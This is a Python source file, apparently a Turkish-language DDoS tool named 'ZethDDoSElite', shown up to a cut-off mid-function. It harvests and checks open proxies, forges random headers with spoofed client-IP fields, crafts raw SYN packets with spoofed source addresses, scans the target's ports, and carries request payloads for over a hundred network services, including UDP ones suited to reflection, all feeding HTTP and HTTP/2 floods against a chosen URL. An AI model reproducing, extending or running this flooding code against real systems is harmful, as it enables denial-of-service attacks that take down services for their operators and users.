import asyncio, aiohttp, random, time, socket, ssl, struct, logging, re, os, base64, string
from urllib.parse import urlparse
from collections import defaultdict
from fake_useragent import UserAgent

try: import httpx; _HTTPX=True
except ImportError: _HTTPX=False
try: import h2.connection, h2.config; _H2=True
except ImportError: _H2=False
try:
    import uvloop; asyncio.set_event_loop_policy(uvloop.EventLoopPolicy()); _UVLOOP=True
except ImportError: _UVLOOP=False

BANNER = r"""
 ███████╗███████╗████████╗██╗  ██╗ ██████╗██╗  ██╗███╗   ██╗
 ╚══███╔╝██╔════╝╚══██╔══╝██║  ██║██╔════╝╚██╗██╔╝████╗  ██║
   ███╔╝ █████╗     ██║   ███████║██║      ╚███╔╝ ██╔██╗ ██║
  ███╔╝  ██╔══╝     ██║   ██╔══██║██║      ██╔██╗ ██║╚██╗██║
 ███████╗███████╗   ██║   ██║  ██║╚██████╗██╔╝ ██╗██║ ╚████║
 ╚══════╝╚══════╝   ╚═╝   ╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝╚═╝  ╚═══╝
                          D  D  o  S
"""
logging.basicConfig(level=logging.CRITICAL)

class Bildirim:
    R={"ok":"\033[92m","bilgi":"\033[96m","uyari":"\033[93m","hata":"\033[91m","vurgu":"\033[95m","sifir":"\033[0m"}
    S=defaultdict(int)
    @classmethod
    def yaz(cls,s,m,i="•"): print(f"{cls.R.get(s,'')}[{i}] {m}{cls.R['sifir']}")
    @classmethod
    def hata(cls,m): cls.yaz("hata",m,"✖")
    @classmethod
    def uyari(cls,m): cls.yaz("uyari",m,"⚠")
    @classmethod
    def bilgi(cls,m): cls.yaz("bilgi",m,"•")
    @classmethod
    def ok(cls,m): cls.yaz("ok",m,"✔")
    @classmethod
    def vurgu(cls,m): cls.yaz("vurgu",m,"★")
    @classmethod
    def saldiri(cls,idx,ad):
        cls.S["duyuru"]+=1
        cls.yaz("vurgu",f"{idx}. Saldırı başlatıldı → {ad}","⚔")
    @classmethod
    def periyodik(cls,i,a,k):
        cls.yaz("ok",f"Toplam istek: {i:,} | Aktif vektör: {a:,} | {k}","✔")
    @classmethod
    def proxy(cls,n,d): cls.yaz("bilgi",f"{n} canlı proxy → {d}","🌐")

def rm(n): return ''.join(random.choices(string.ascii_letters+string.digits,k=n))
def rip(): return ".".join(str(random.randint(1,254)) for _ in range(4))
def rhex(n): return ''.join(random.choices("0123456789abcdef",k=n))

_UA = UserAgent()
def yeni_ua():
    try: return _UA.random
    except Exception: return f"Mozilla/5.0 (X{random.randint(1,999)}) Chrome/{random.randint(80,130)}.0"

_HDR_POOL = ["X-Forwarded-For","X-Real-IP","X-Originating-IP","X-Client-IP","X-Remote-IP",
    "X-Remote-Addr","CF-Connecting-IP","True-Client-IP","X-ProxyUser-Ip","X-Cluster-Client-IP",
    "X-Proxy-ID","X-Forwarded-Host","X-Forwarded-Proto","Forwarded","Via","X-Cache",
    "X-Cache-Lookup","Akamai-Origin-Hop","X-Akamai-Config-Log","X-Edge-IP","X-Edge-Location",
    "X-Original-URL","X-Rewrite-URL","X-Forwarded-Server","X-Forwarded-Port","X-Request-Start",
    "X-Request-ID","X-Correlation-ID","X-Trace-ID","X-B3-TraceId","X-B3-SpanId"]

def baslik_uret(host, yontem="GET"):
    h = {"Host":host,"User-Agent":yeni_ua()}
    h["Accept"]=random.choice(["*/*","text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8","application/json","text/plain","application/ld+json","image/avif,image/webp,*/*;q=0.8"])
    h["Accept-Language"]=random.choice(["tr-TR,tr;q=0.9,en;q=0.8","en-US,en;q=0.9","de-DE,de;q=0.9","fr-FR,fr;q=0.9","ja-JP,ja;q=0.9"])
    h["Accept-Encoding"]=random.choice(["gzip, deflate, br, zstd","gzip, deflate","br","identity","gzip"])
    h["Connection"]=random.choice(["keep-alive","close","Keep-Alive"])
    h["Cache-Control"]=random.choice(["no-cache","no-store","max-age=0","private","only-if-cached"])
    h["Pragma"]=random.choice(["no-cache",""])
    h["DNT"]="1"; h["Upgrade-Insecure-Requests"]="1"
    h["Sec-Fetch-Dest"]=random.choice(["document","empty","image","script","style","font","iframe"])
    h["Sec-Fetch-Mode"]=random.choice(["navigate","cors","no-cors","same-origin","websocket"])
    h["Sec-Fetch-Site"]=random.choice(["none","same-origin","cross-site","same-site"])
    h["Sec-Fetch-User"]="?1"
    h["Sec-CH-UA"]=f'"Chromium";v="{random.randint(100,130)}", "Google Chrome";v="{random.randint(100,130)}"'
    h["Sec-CH-UA-Mobile"]=random.choice(["?0","?1"])
    h["Sec-CH-UA-Platform"]=random.choice(['"Windows"','"macOS"','"Linux"','"Android"','"iOS"'])
    h["Referer"]=f"https://{random.choice(['google','bing','yahoo','duckduckgo','yandex'])}.com/?q={rm(8)}"
    h["Origin"]=f"https://{rm(6)}.com"
    h["Cookie"]=f"id={rhex(16)}; session={rhex(32)}; _ga=GA1.2.{random.randint(10**9,10**10)}"
    if random.random()<0.7: h["Authorization"]=f"Bearer {rhex(48)}"
    for k in random.sample(_HDR_POOL, random.randint(4,12)):
        h[k]=rip() if "IP" in k or "ip" in k else rhex(random.randint(8,32))
    if random.random()<0.3: h["Range"]=f"bytes=0-{random.randint(10**4,10**7)}"
    if random.random()<0.2: h["Expect"]="100-continue"
    if random.random()<0.2: h["TE"]=random.choice(["trailers","trailers, deflate"])
    if random.random()<0.15: h["X-HTTP-Method-Override"]=random.choice(["GET","POST","PUT","DELETE","PATCH"])
    items=list(h.items()); random.shuffle(items)
    return dict(items)

def dns_sunucusu_bul(host):
    a=[]
    try:
        for s in open("/etc/resolv.conf"):
            m=re.match(r"nameserver\s+(\d+\.\d+\.\d+\.\d+)",s)
            if m: a.append(m.group(1))
    except Exception: pass
    try:
        for b in socket.getaddrinfo(host,None):
            if b[4][0]: a.append(b[4][0])
    except Exception: pass
    a+=["8.8.8.8","1.1.1.1","9.9.9.9","208.67.222.222"]
    g=set(); out=[]
    for x in a:
        if x not in g: g.add(x); out.append(x)
    return out

# =============== PROXY ===============
class ProxyAvcisi:
    HTTP=["https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
          "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
          "https://proxyspace.pro/http.txt",
          "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=5000&country=all&ssl=all&anonymity=all"]
    HTTPS=["https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/https.txt"]
    S4=["https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks4.txt"]
    S5=["https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks5.txt",
        "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks5.txt",
        "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=socks5&timeout=5000&country=all&ssl=all&anonymity=all"]
    DESEN=re.compile(r"(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}):(\d{2,5})")
    def __init__(self,cikti="proxies.txt",hedef_adet=100,dogrula_adet=200):
        self.cikti=cikti; self.hedef_adet=hedef_adet; self.dogrula_adet=dogrula_adet
        self.ham={"http":set(),"https":set(),"socks4":set(),"socks5":set()}
    async def _cek(self,o,u,t):
        try:
            async with o.get(u,timeout=aiohttp.ClientTimeout(total=4)) as r:
                if r.status!=200: return
                txt=await r.text(errors="ignore")
                for m in self.DESEN.finditer(txt):
                    try:
                        if 1<=int(m.group(2))<=65535: self.ham[t].add(f"{m.group(1)}:{m.group(2)}")
                    except ValueError: pass
        except Exception: pass
    async def _d_http(self,o,p):
        try:
            async with o.get("http://httpbin.org/ip",proxy=f"http://{p}",timeout=aiohttp.ClientTimeout(total=3)) as r:
                if r.status==200: await r.read(); return True
        except Exception: return False
        return False
    def _d_socks_sync(self,p,tip):
        try:
            ip,port=p.split(":"); s=socket.socket(); s.settimeout(3); s.connect((ip,int(port)))
            if tip=="socks5":
                s.sendall(b"\x05\x01\x00")
                if s.recv(2)!=b"\x05\x00": s.close(); return False
            else:
                s.sendall(b"\x04\x01\x00\x50"+socket.inet_aton("1.1.1.1")+b"\x00")
                if len(s.recv(8))<2: s.close(); return False
            s.close(); return True
        except Exception: return False
    async def avla(self):
        Bildirim.bilgi("Canlı proxy avcısı başlatıldı...")
        async with aiohttp.ClientSession(connector=aiohttp.TCPConnector(limit=300,ssl=False)) as o:
            g=[self._cek(o,u,"http") for u in self.HTTP]+[self._cek(o,u,"https") for u in self.HTTPS]+[self._cek(o,u,"socks4") for u in self.S4]+[self._cek(o,u,"socks5") for u in self.S5]
            await asyncio.gather(*g,return_exceptions=True)
        Bildirim.bilgi(f"Ham: http={len(self.ham['http'])}, https={len(self.ham['https'])}, s4={len(self.ham['socks4'])}, s5={len(self.ham['socks5'])}")
        ch,cht=[],[]
        async with aiohttp.ClientSession(connector=aiohttp.TCPConnector(limit=500,ssl=False,force_close=True)) as o:
            ha=list(self.ham["http"])[:self.dogrula_adet]; hta=list(self.ham["https"])[:self.dogrula_adet//2]
            hs=await asyncio.gather(*[self._d_http(o,p) for p in ha],return_exceptions=True)
            hts=await asyncio.gather(*[self._d_http(o,p) for p in hta],return_exceptions=True)
            ch=[p for p,ok in zip(ha,hs) if ok is True]; cht=[p for p,ok in zip(hta,hts) if ok is True]
        loop=asyncio.get_event_loop()
        async def socks_top(liste,tip,lim):
            a=liste[:lim]; g=[loop.run_in_executor(None,self._d_socks_sync,p,tip) for p in a]
            r=await asyncio.gather(*g,return_exceptions=True); return [p for p,ok in zip(a,r) if ok is True]
        c4=await socks_top(list(self.ham["socks4"]),"socks4",self.dogrula_adet//2)
        c5=await socks_top(list(self.ham["socks5"]),"socks5",self.dogrula_adet//2)
        et=[]
        for p in ch: et.append({"adres":p,"protokol":"http"})
        for p in cht: et.append({"adres":p,"protokol":"https"})
        for p in c4: et.append({"adres":p,"protokol":"socks4"})
        for p in c5: et.append({"adres":p,"protokol":"socks5"})
        random.shuffle(et); et=et[:self.hedef_adet]
        with open(self.cikti,"w") as f:
            for e in et: f.write(f"{e['protokol']}://{e['adres']}\n")
        Bildirim.proxy(len(et),f"http:{len(ch)}, https:{len(cht)}, s4:{len(c4)}, s5:{len(c5)}")
        if not et: et=[{"adres":"","protokol":"direkt"}]
        return et

# =============== RAW SYN ===============
def raw_syn(host,port):
    try: hedef=socket.gethostbyname(host)
    except Exception: return False
    try:
        s=socket.socket(socket.AF_INET,socket.SOCK_RAW,socket.IPPROTO_TCP)
        s.setsockopt(socket.IPPROTO_IP,socket.IP_HDRINCL,1)
    except Exception: return False
    try:
        kip=rip(); kport=random.randint(1024,65535); seq=random.randint(0,0xFFFFFFFF)
        ip=struct.pack("!BBHHHBBH4s4s",0x45,0,40,random.randint(0,0xFFFF),0,random.randint(32,128),6,0,socket.inet_aton(kip),socket.inet_aton(hedef))
        fl=(5<<12)|0x002; th=struct.pack("!HHLLHHHH",kport,port,seq,0,fl,65535,0,0)
        psh=socket.inet_aton(kip)+socket.inet_aton(hedef)+struct.pack("!BBH",0,6,len(th))+th
        if len(psh)%2: psh+=b"\x00"
        t=sum(struct.unpack(f"!{len(psh)//2}H",psh)); t=(t>>16)+(t&0xFFFF); t+=t>>16
        th=struct.pack("!HHLLHHHH",kport,port,seq,0,fl,65535,(~t)&0xFFFF,0)
        s.sendto(ip+th,(hedef,0)); s.close(); return True
    except Exception:
        try: s.close()
        except: pass
        return False

# =============== SERVİS HARİTASI ===============
SERVIS={21:"ftp",22:"ssh",23:"telnet",25:"smtp",79:"finger",88:"kerberos",110:"pop3",111:"rpc",119:"nntp",123:"ntp",135:"msrpc",137:"netbios",138:"netbios",139:"netbios",143:"imap",161:"snmp",162:"snmp",177:"xdmcp",179:"bgp",194:"irc",389:"ldap",445:"smb",465:"smtp",500:"isakmp",512:"exec",513:"login",514:"syslog",515:"lpd",520:"rip",540:"uucp",548:"afp",554:"rtsp",587:"smtp",623:"ipmi",631:"ipp",636:"ldaps",873:"rsync",990:"ftps",993:"imaps",995:"pop3s",1080:"socks",1099:"rmi",1194:"openvpn",1433:"mssql",1521:"oracle",1701:"l2tp",1723:"pptp",1883:"mqtt",1900:"ssdp",2049:"nfs",2181:"zookeeper",2375:"docker",2376:"docker",2379:"etcd",2380:"etcd",2424:"orientdb",2483:"oracle",2484:"oracle",27015:"steam",27017:"mongo",27018:"mongo",27019:"mongo",28017:"mongo",3000:"grafana",3306:"mysql",3389:"rdp",3690:"svn",4000:"node",4369:"erlang",4444:"blaster",4505:"salt",4506:"salt",5000:"docker_reg",5001:"ipfs",5038:"asterisk",5060:"sip",5061:"sip_tls",5222:"xmpp",5269:"xmpp",5353:"mdns",5432:"postgres",5555:"adb",5601:"kibana",5672:"amqp",5683:"coap",5900:"vnc",5901:"vnc",5938:"teamviewer",5984:"couchdb",6000:"x11",6379:"redis",6443:"k8s",6667:"irc",7001:"weblogic",7199:"cassandra",7474:"neo4j",7687:"neo4j",8000:"http",8008:"http",8009:"ajp",8080:"http",8081:"http",8086:"influx",8088:"yarn",8090:"http",8091:"couchbase",8123:"clickhouse",8161:"activemq",8180:"http",8200:"vault",8300:"consul",8333:"btc",8443:"https",8500:"consul",8529:"arango",8834:"nessus",8888:"http",8983:"solr",9000:"phpfpm",9001:"tor",9042:"cassandra",9090:"prometheus",9092:"kafka",9100:"printer",9160:"cassandra",9200:"elastic",9300:"elastic",9418:"git",9443:"https",9600:"opc",9999:"http",10000:"webmin",10250:"kubelet",10255:"kubelet",11211:"memcached",15672:"rabbitmq",16379:"redis",17017:"mongo",20000:"dnp3",25565:"minecraft",50000:"db2",50070:"hdfs",61616:"activemq",62078:"iphone",53:"dns",69:"tftp",19:"chargen",7:"echo",17:"qotd",5355:"llmnr",3702:"wsd",4789:"vxlan",8472:"flannel",51820:"wireguard",3478:"stun",19302:"stun",6881:"bittorrent",6882:"bittorrent",6883:"bittorrent",6884:"bittorrent",6885:"bittorrent",6886:"bittorrent",6887:"bittorrent",6888:"bittorrent",6889:"bittorrent",6890:"bittorrent"}

UDP_SET={53,69,19,7,17,88,123,137,138,161,162,177,500,514,520,623,631,1194,1434,1701,1900,3478,3702,4789,5060,51820,5353,5355,5683,6881,6882,6883,6884,6885,6886,6887,6888,6889,6890,8472,11211,19302,27015}

# =============== GERÇEK PAYLOAD TABLOSU ===============
# Her protokol kendi RFC'sine uygun gerçek mesaj.
# Sadece binary format protokolleri (Steam, iPhone, VNC-auth, oauth) placeholder.
def payload(ad):
    # --- TCP servisleri ---
    if ad=="ftp": return b"USER anonymous\r\nPASS flood@example.com\r\nSYST\r\n"
    if ad=="ssh": return b"SSH-2.0-OpenSSH_8.9p1 Ubuntu-3\r\n"
    if ad=="telnet": return bytes([0xFF,0xFD,0x18,0xFF,0xFD,0x20,0xFF,0xFD,0x23,0xFF,0xFD,0x27])
    if ad=="smtp": return b"EHLO flood.example\r\nMAIL FROM:<a@b.example>\r\nRCPT TO:<c@d.example>\r\nDATA\r\nSubject: x\r\n\r\nx\r\n.\r\n"
    if ad=="finger": return b"root\r\n"
    if ad=="pop3": return b"CAPA\r\nUSER a\r\nPASS b\r\n"
    if ad=="nntp": return b"LIST\r\n"
    if ad=="msrpc": return b"\x05\x00\x0b\x03\x10\x00\x00\x00\x48\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00\x00"
    if ad=="netbios": return b"\x82\x28\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00 CKAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\x00\x00\x21\x00\x01"
    if ad=="imap": return b"a1 CAPABILITY\r\n"
    if ad=="irc": return b"NICK a\r\nUSER a 0 * :a\r\n"
    if ad=="ldap": return bytes.fromhex("300c020101600702010304008000")
    if ad=="ldaps": return b"\x16\x03\x01\x00\x2f\x01\x00\x00\x2b\x03\x03"
    if ad=="smb": return b"\x00\x00\x00\x85\xffSMB\x72\x00\x00\x00\x00\x18\x53\xc8\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\xff\xfe\x00\x00\x00\x00\x00\x31\x00\x02NT LM 0.12\x00\x02SMB 2.002\x00\x02SMB 2.10\x00"
    if ad=="isakmp": return b"\x00"*8+b"\x01\x10\x02\x00\x00\x00\x00\x00\x00\x00\x00\x14\x00\x00\x00\x00\x00\x00\x00\x00"
    if ad=="exec": return b"\x00"
    if ad=="login": return b"\x00"
    if ad=="lpd": return b"\x02x\n"
    if ad=="uucp": return b"\x00"
    if ad=="afp": return b"AFP3.4"
    if ad=="rtsp": return b"OPTIONS rtsp://x/ RTSP/1.0\r\nCSeq: 1\r\n\r\n"
    if ad=="ipmi": return b"\x06\x00\xff\x07\x00\x00\x00\x00\x00\x00\x00\x00\x00\x09\x20\x18\xc8\x81\x00\x38\x8e\x04\xb5"
    if ad=="rsync": return b"@RSYNCD: 30.0\n"
    if ad=="nfs": return b"\x80\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
    if ad=="socks": return b"\x05\x01\x00"
    if ad=="rmi": return b"JRMI\x00\x02\x4b"
    if ad=="mssql": return b"\x12\x01\x00\x2f\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
    if ad=="oracle": return b"\x00\x6c\x00\x00\x01\x00\x00\x00\x01\x31\x2e\x30\x00\x00\x00\x00"
    if ad=="mqtt": return b"\x10\x0c\x00\x04MQTT\x04\x02\x00\x3c\x00\x00"
    if ad=="zookeeper": return b"\x00\x00\x00\x00\x00\x00\x00\x2c\x00\x00\x00\x00"
    if ad=="docker": return b"GET /version HTTP/1.1\r\nHost: x\r\n\r\n"
    if ad=="etcd": return b"GET /v2/keys/ HTTP/1.1\r\nHost: x\r\n\r\n"
    if ad=="orientdb": return b"\x00\x00\x00\x13\x0f\x4f\x72\x69\x65\x6e\x74\x44\x42\x00\x00"
    if ad=="grafana": return b"GET /api/health HTTP/1.1\r\nHost: x\r\n\r\n"
    if ad=="mysql": return b"\x4a\x00\x00\x00\x0a\x38\x2e\x30\x2e\x33\x32\x00\x09\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
    if ad=="rdp": return b"\x03\x00\x00\x13\x0e\xe0\x00\x00\x00\x00\x00\x01\x00\x08\x00\x03\x00\x00\x00"
    if ad=="svn": return b"( 2 ( edit-pipeline S:VERSION ) ) "
    if ad=="node": return b"GET / HTTP/1.1\r\nHost: x\r\n\r\n"
    if ad=="erlang": return b"\x00\x0b\x00\x00\x00\x00\x00\x00\x00\x00"
    if ad=="blaster": return b"\x05\x00\x0b\x03\x10\x00\x00\x00\x48\x00\x00\x00"
    if ad=="salt": return b"POST /run HTTP/1.1\r\nHost: x\r\nContent-Length: 0\r\n\r\n"
    if ad=="docker_reg": return b"GET /v2/ HTTP/1.1\r\nHost: x\r\n\r\n"
    if ad=="ipfs": return b"GET /api/v0/id HTTP/1.1\r\nHost: x\r\n\r\n"
    if ad=="asterisk": return b"Action: Status\r\n\r\n"
    if ad=="sip": return b"OPTIONS sip:test@test SIP/2.0\r\nVia: SIP/2.0/UDP 1.1.1.1\r\nMax-Forwards: 70\r\n\r\n"
    if ad=="sip_tls": return b"\x16\x03\x01\x00\x2f"
    if ad=="xmpp": return b"<?xml version='1.0'?><stream:stream xmlns:stream='http://etherx.jabber.org/streams' xmlns='jabber:client' to='x' version='1.0'>"
    if ad=="postgres": return struct.pack(">II",8,80877103)
    if ad=="adb": return b"CNXN\x00\x00\x00\x01\x00\x10\x00\x00\x07\x00\x00\x00\x32\x02\x00\x00\xbc\xb1\xa7\xb1host::\x00"
    if ad=="kibana": return b"GET /api/status HTTP/1.1\r\nHost: x\r\n\r\n"
    if ad=="amqp": return b"AMQP\x00\x00\x09\x01"
    if ad=="vnc": return b"RFB 003.008\n"
    if ad=="teamviewer": return b"\x11\x30\x00\x00\x00\x00\x00\x00"
    if ad=="couchdb": return b"GET / HTTP/1.1\r\nHost: x\r\n\r\n"
    if ad=="x11": return b"l\x00\x0b\x00\x00\x00\x00\x00\x00\x00\x00\x00"
    if ad=="redis": return b"*1\r\n$4\r\nPING\r\n"
    if ad=="k8s": return b"GET /api HTTP/1.1\r\nHost: x\r\n\r\n"
    if ad=="weblogic": return b"t3 12.2.1\nAS:255\nHL:19\nMS:10000000\nPU:t3://x\n\n"
    if ad=="cassandra": return b"\x04\x00\x00\x00\x00\x00\x00\x00"
    if ad=="neo4j": return b"\x60\x60\xb0\x17\x00\x00\x00\x04\x00\x00\x00\x00"
    if ad=="http": return b"GET /"+rm(8).encode()+b" HTTP/1.1\r\nHost: x\r\n\r\n"
    if ad=="https": return b"\x16\x03\x01\x00\x2f\x01\x00\x00\x2b\x03\x03"
    if ad=="ajp": return b"\x12\x34\x00\x01\x09\x05\x00\x02\x00\x01\x00\x00"
    if ad=="influx": return b"GET /ping HTTP/1.1\r\nHost: x\r\n\r\n"
    if ad=="yarn": return b"GET /ws/v1/cluster/info HTTP/1.1\r\nHost: x\r\n\r\n"
    if ad=="couchbase": return b"GET /pools HTTP/1.1\r\nHost: x\r\n\r\n"
    if ad=="clickhouse": return b"SELECT 1"
    if ad=="activemq": return b"GET /api/jolokia/version HTTP/1.1\r\nHost: x\r\n\r\n"
    if ad=="vault": return b"GET /v1/sys/health HTTP/1.1\r\nHost: x\r\n\r\n"
    if ad=="consul": return b"GET /v1/agent/self HTTP/1.1\r\nHost: x\r\n\r\n"
    if ad=="btc": return b"\xf9\xbe\xb4\xd9version\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
    if ad=="arango": return b"GET /_api/version HTTP/1.1\r\nHost: x\r\n\r\n"
    if ad=="nessus": return b"GET / HTTP/1.1\r\nHost: x\r\n\r\n"
    if ad=="solr": return b"GET /solr/admin/info/system HTTP/1.1\r\nHost: x\r\n\r\n"
    if ad=="phpfpm": return b"\x01\x01\x00\x01\x00\x08\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
    if ad=="tor": return b"\x05\x01\x00"
    if ad=="prometheus": return b"GET /-/healthy HTTP/1.1\r\nHost: x\r\n\r\n"
    if ad=="kafka": return b"\x00\x00\x00\x0c\x00\x00\x00\x00\x00\x00\x00\x00"
    if ad=="printer": return b"GET / HTTP/1.1\r\nHost: x\r\n\r\n"
    if ad=="elastic": return b"GET /_cat/indices HTTP/1.1\r\nHost: x\r\n\r\n"
    if ad=="git": return b"git-upload-pack /x\x00host=x\x00"
    if ad=="opc": return b"HEL\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
    if ad=="webmin": return b"GET / HTTP/1.1\r\nHost: x\r\n\r\n"
    if ad=="kubelet": return b"GET /metrics HTTP/1.1\r\nHost: x\r\n\r\n"
    if ad=="rabbitmq": return b"GET /api/overview HTTP/1.1\r\nHost: x\r\n\r\n"
    if ad=="dnp3": return b"\x05\x64\x05\xc0\x01\x00\x00\x04\xe9\x21\x00\x07\x01\x00\x00\x00\x00\x06"
    if ad=="minecraft": return b"\x0e\x00\xff\xff\x0f\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
    if ad=="db2": return b"\x00\x00\x00\x4a\x00\x00\x00\x00\x00\x00\x00\x00"
    if ad=="hdfs": return b"GET /jmx HTTP/1.1\r\nHost: x\r\n\r\n"
    if ad=="iphone": return b"\x00\x00\x00\x00"
    if ad=="wsd": return b'<?xml version="1.0"?><soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope"><soap:Body><Probe xmlns="http://schemas.xmlsoap.org/ws/2005/04/discovery"/></soap:Body></soap:Envelope>'
    if ad=="wireguard": return b"\x01\x00\x00\x00" + b"\x00"*44
    # --- UDP servisleri ---
    if ad=="kerberos": return b"\x00"*6 + b"\x0a" + b"\x00"*7
    if ad=="ntp": return b"\x17\x00\x03\x2a" + b"\x00"*44
    if ad=="snmp": return bytes.fromhex("302602010004067075626c6963a019020101020100020100300b300906052b060102010500")
    if ad=="xdmcp": return b"\x00\x01\x00\x02\x00\x00\x00\x00"
    if ad=="bgp": return b"\xff"*16 + b"\x13\x04" + b"\x00"*17
    if ad=="syslog": return b"<14>1 - - - - - flood\r\n"
    if ad=="rip": return b"\x02\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
    if ad=="ipp": return b"\x01\x01\x00\x0b\x00\x00\x00\x01\x01"
    if ad=="ssdp": return b"M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\nMAN: \"ssdp:discover\"\r\nMX: 1\r\nST: ssdp:all\r\n\r\n"
    if ad=="mdns": return b"\x00\x00\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00\x05_http\x04_tcp\x05local\x00\x00\x0c\x00\x01"
    if ad=="coap": return b"\x40\x01\x00\x00"
    if ad=="stun": return struct.pack(">HHI",0x0001,0,0x2112A442)+os.urandom(12)
    if ad=="tftp": return b"\x00\x01" + rm(4).encode() + b"\x00octet\x00"
    if ad=="chargen": return b"x"
    if ad=="echo": return b"x"
    if ad=="qotd": return b"x"
    if ad=="llmnr": return b"\x00\x00\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00\x01a\x00\x00\x01\x00\x01"
    if ad=="vxlan": return b"\x08\x00\x00\x00\x00\x00\x01\x00" + os.urandom(16)
    if ad=="flannel": return b"\x00" * 8
    if ad=="bittorrent": return b"\x00\x00d1:ad2:id20:" + b"a"*20 + b"e1:q4:ping1:t2:\x00\x001:y1:qe"
    if ad=="steam": return b"\xff\xff\xff\xffTSource Engine Query\x00"
    if ad=="isakmp": return b"\x00"*16
    if ad=="nfs": return b"\x80\x00\x00\x00\x00\x00\x00\x00"
    # --- DNS özel yapı (random ID + tip) ---
    if ad=="dns": return struct.pack(">HHHHHH",random.randint(0,65535),0x0100,1,0,0,0)+b"\x03www\x07example\x03com\x00"+struct.pack(">HH",random.choice([1,2,5,6,12,15,16,28,33,255]),1)
    # --- Bilinmeyen için gerçek boş yerine boş ---
    return b""

# =============== ANA SINIF ===============
class ZethDDoSElite:
    def __init__(self,hedef_url,sure=120,proxy_listesi=None,es=500):
        self.hedef_url=hedef_url; self.sure=sure
        self.proxy_listesi=proxy_listesi or [{"adres":"","protokol":"direkt"}]
        self.es=max(1,es); self.sem=asyncio.Semaphore(self.es)
        self.istatistik=defaultdict(int)
        self._toplam=0; self._son_periyod=0
        self._parse_hedef()
        self.dns_sunuculari=dns_sunucusu_bul(self.host)
        self.acik_tcp=set()  # pre-flight sonucu
        self.vektor_sayaci=[]
        self._httpx=None
        if _HTTPX:
            self._httpx=httpx.AsyncClient(http2=True,verify=False,timeout=2.0,
                limits=httpx.Limits(max_connections=self.es*2,max_keepalive_connections=self.es*2))
    def _parse_hedef(self):
        p=urlparse(self.hedef_url); self.host=p.hostname
        self.port=p.port or (443 if p.scheme=="https" else 80)
        self.yol=p.path or "/"; self.sema=p.scheme
        try: self.hedef_ip=socket.gethostbyname(self.host)
        except Exception: self.hedef_ip=self.host
    def _cb(self): return f"cb={int(time.time()*1000)}{random.randint(0,999)}"
    def _say(self,ad=None,n=1):
        self._toplam+=n
        if ad:
            self.istatistik[ad]+=1
            Bildirim.S[ad]+=1
        t=time.time()
        if t-self._son_periyod>=3:
            self._son_periyod=t
            aktif=len([k for k,v in self.istatistik.items() if v>0 and not k.endswith("_hata")])
            Bildirim.periyodik(self._toplam,aktif,f"Açık port: {len(self.acik_tcp)}")

    # ---------- PRE-FLIGHT DOĞRULAMA ----------
    async def _porta_dogrula(self):
        """Her TCP servis portuna gerçek connect probe at. Açık olanları döndür."""
        Bildirim.bilgi(f"{len(SERVIS)} port pre-flight doğrulanıyor...")
        tcp_ports=[p for p in SERVIS if p not in UDP_SET]
        async def probe(port):
            try:
                r,w=await asyncio.wait_for(asyncio.open_connection(self.hedef_ip,port),timeout=1.2)
                w.close()
                try: await w.wait_closed()
                except Exception: pass
                return port
            except Exception:
                return None
        results=await asyncio.gather(*[probe(p) for p in tcp_ports],return_exceptions=True)
        acik={r for r in results if isinstance(r,int)}
        Bildirim.ok(f"Pre-flight: {len(acik)}/{len(tcp_ports)} TCP port açık | "
                    f"{len(SERVIS)-len(tcp_ports)} UDP port varsayılan açık")
        return acik

    # ---------- HTTP ----------
    async def _http(self,o,pm,metot="GET",path=None,hdr=None):
        async with self.sem:
            try:
                path=path or self.yol
                url=f"{self.sema}://{self.host}:{self.port}{path}?{self._cb()}"
                h=baslik_uret(self.host,metot)
                if hdr: h.update(hdr)
                proxy=f"http://{pm['adres']}" if pm["protokol"] in ("http","https") and pm["adres"] else None
                async with o.request(metot,url,headers=h,proxy=proxy,ssl=False,
                                     timeout=aiohttp.ClientTimeout(total=0.8)) as r:
                    try: await r.read()
                    except Exception: pass
                    self._say("http")
            except Exception: self._say("http_hata",0)

    async def _http2(self,pm,metot="GET"):
        async with self.sem:
            if _HTTPX:
                try:
                    kw={}
                    if pm["protokol"] in ("http","https") and pm["adres"]: kw["proxy"]=f"http://{pm['adres']}"
                    async with self._httpx.stream(metot,self.hedef_url,headers=baslik_uret(self.host,metot),**kw) as r:
                        async for _ in r.aiter_raw(): pass
                    self._say("http2"); return
                except Exception: self._say("http2_hata",0)
            if _H2:
                try:
                    ctx=ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
                    ctx.set_alpn_protocols(["h2"])
                    r,w=await asyncio.open_connection(self.host,self.port,ssl=ctx)
                    cfg=h2.config.H2Configuration(client_side=True,header_encoding="utf-8")
